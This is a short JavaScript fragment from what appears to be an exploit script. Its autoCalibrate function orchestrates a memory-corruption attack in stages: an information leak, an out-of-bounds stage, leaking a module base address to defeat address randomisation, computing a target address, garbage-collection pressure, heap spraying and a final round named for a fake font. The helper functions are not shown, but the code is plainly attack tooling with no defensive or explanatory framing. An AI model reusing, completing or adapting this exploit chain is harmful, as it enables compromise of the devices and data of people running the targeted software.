//#region Flow
function autoCalibrate() {
  const runtime = {
    keysInGetter: TUNING.keysInGetter,
    spray: TUNING.spray,
    finalSpray: TUNING.finalSpray,
    chunk: null,
    moduleBase: null,
    requestAddr: null,
  };
  runStageLeak(runtime);
  stageOob(runtime);
  leakModuleBase(runtime);
  logger.info(`Module base: ${toHex(runtime.moduleBase)}`);
  const layout = activeLayout();
  const requestAddr = BigInt(runtime.chunk) + BigInt(layout.dataDelta) + BigInt(layout.inlineRequestOffset);
  if (requestAddr <= 0n) fail('Unable to resolve request address: ' + toHex(requestAddr));
  runtime.requestAddr = requestAddr;
  dropStringRefs();
  gcPressure();
  const spray = stageFinalSpray(runtime);
  if (spray.length !== runtime.finalSpray) fail('Unable to prepare final spray', { expected: runtime.finalSpray });
  runFinalRound(runtime, 'galberik_2_0_fake_font_final');
  logger.info(`Notification sent: ${NOTIFY_TEXT}`);
}
//#endregion
